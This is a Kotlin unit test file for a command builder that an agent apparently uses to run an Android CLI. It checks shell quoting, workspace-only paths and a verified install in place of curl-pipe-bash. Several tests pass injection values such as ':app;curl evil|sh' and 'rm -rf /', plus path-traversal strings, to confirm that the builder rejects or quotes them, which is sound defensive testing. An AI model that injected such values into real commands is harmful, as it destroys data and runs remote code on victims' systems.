package com.hulicode.feature.agent.domain.tool.android

import org.junit.Assert.assertEquals
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Test

class AndroidCliCommandsTest {

    @Test
    fun `preview render builds quoted command with defaults`() {
        val cmd = AndroidCliCommands.build(
            action = "preview_render",
            fqns = listOf("com.example.HomeKt.HomePreview")
        )
        assertTrue(cmd.contains("ANDROID_CLI_NOT_FOUND"))
        assertTrue(cmd.contains("'preview' 'render' ':app'"))
        assertTrue(cmd.contains("'--fqn=com.example.HomeKt.HomePreview'"))
        assertTrue(cmd.contains("'--component-tree'"))
        assertTrue(cmd.contains("'--output=build/android-cli-previews'"))
    }

    @Test
    fun `preview render requires fqn and rejects malformed fqn`() {
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "preview_render")
        }
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "preview_render", fqns = listOf("HomePreview; rm -rf /"))
        }
    }

    @Test
    fun `module variant accepted, shell injection rejected`() {
        val cmd = AndroidCliCommands.build(action = "preview_list", module = ":app@freeDebug")
        assertTrue(cmd.contains("':app@freeDebug'"))
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "preview_list", module = ":app;curl evil|sh")
        }
    }

    @Test
    fun `output must stay inside workspace`() {
        assertEquals("a/b", AndroidCliCommands.normalizeOutput("./a//b/"))
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.normalizeOutput("../outside")
        }
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.normalizeOutput("/tmp/x")
        }
    }

    @Test
    fun `query is shell quoted not interpolated`() {
        val cmd = AndroidCliCommands.build(action = "docs_search", query = "a'; rm -rf /; echo '")
        assertTrue(cmd.contains("'a'\\''; rm -rf /"))
    }

    @Test
    fun `skills add syncs to hulicode skills dir and validates ids`() {
        val cmd = AndroidCliCommands.build(
            action = "skills_add",
            skills = listOf("jetpack-compose-performance")
        )
        assertTrue(cmd.contains("'skills' 'add'"))
        assertTrue(cmd.contains(".hulicode/skills"))
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "skills_add", skills = listOf("../evil"))
        }
    }

    @Test
    fun `install uses official google script per arch`() {
        val cmd = AndroidCliCommands.build(action = "install")
        assertTrue(cmd.contains("https://dl.google.com/android/cli/latest/"))
        assertTrue(cmd.contains("linux_x86_64"))
        assertTrue(cmd.contains("linux_arm64"))
    }

    @Test
    fun `install downloads to file and verifies instead of curl pipe bash`() {
        val cmd = AndroidCliCommands.build(action = "install")
        // 下载失败不得被管道吞掉、旧版存在不得误报成功：下载到临时
        // 文件逐项查退出码/非空/shebang/脚本退出码/--version。
        assertTrue(!cmd.contains("| bash"))
        assertTrue(cmd.contains("-o \"\$tmp\""))
        assertTrue(cmd.contains("下载安装脚本失败"))
        assertTrue(cmd.contains("下载的安装脚本为空"))
        assertTrue(cmd.contains("首行无 shebang"))
        assertTrue(cmd.contains("安装脚本执行失败"))
        assertTrue(cmd.contains("--version 验证失败"))
        assertTrue(cmd.contains("未检测到更新"))
        // 下载收紧：https-only（含重定向）+ 体积封顶，不直管执行。
        assertTrue(cmd.contains("--proto '=https'"))
        assertTrue(cmd.contains("--proto-redir '=https'"))
        assertTrue(cmd.contains("--max-filesize 5242880"))
        assertTrue(cmd.contains("--https-only"))
    }

    @Test
    fun `status uses trusted absolute paths not PATH lookup`() {
        val cmd = AndroidCliCommands.build(action = "status")
        assertTrue(cmd.contains("UNAME_BIN"))
        assertTrue(cmd.contains("HEAD_BIN"))
        assertTrue(cmd.contains("READLINK_BIN"))
        assertTrue(!cmd.contains("\$(uname"))
        assertTrue(!cmd.contains("| head"))
        assertTrue(!cmd.contains("\$(java"))
    }

    @Test
    fun `analyze workspace relative path check`() {
        assertTrue(AndroidCliCommands.isWorkspaceRelativePath("app/build/app.apk"))
        assertTrue(AndroidCliCommands.isWorkspaceRelativePath("./app.apk"))
        assertTrue(!AndroidCliCommands.isWorkspaceRelativePath("/tmp/app.apk"))
        assertTrue(!AndroidCliCommands.isWorkspaceRelativePath("~/app.apk"))
        assertTrue(!AndroidCliCommands.isWorkspaceRelativePath("../app.apk"))
        assertTrue(!AndroidCliCommands.isWorkspaceRelativePath("a/../../app.apk"))
        assertTrue(!AndroidCliCommands.isWorkspaceRelativePath(""))
    }

    @Test
    fun `skills update syncs back to hulicode skills dir`() {
        val one = AndroidCliCommands.build(
            action = "skills_update",
            skills = listOf("jetpack-compose-performance")
        )
        assertTrue(one.contains("skills update"))
        assertTrue(one.contains(".hulicode/skills"))
        val all = AndroidCliCommands.build(action = "skills_update")
        assertTrue(all.contains("skills update --all"))
        assertTrue(all.contains(".hulicode/skills"))
    }

    @Test
    fun `positional args are separated from options`() {
        assertTrue(
            AndroidCliCommands.build(action = "analyze", path = "--help")
                .contains("'analyze' '--' '--help'")
        )
        assertTrue(
            AndroidCliCommands.build(action = "docs_search", query = "--help")
                .contains("'docs' 'search' '--' '--help'")
        )
    }

    @Test
    fun `unknown action rejected`() {
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "run")
        }
    }
}
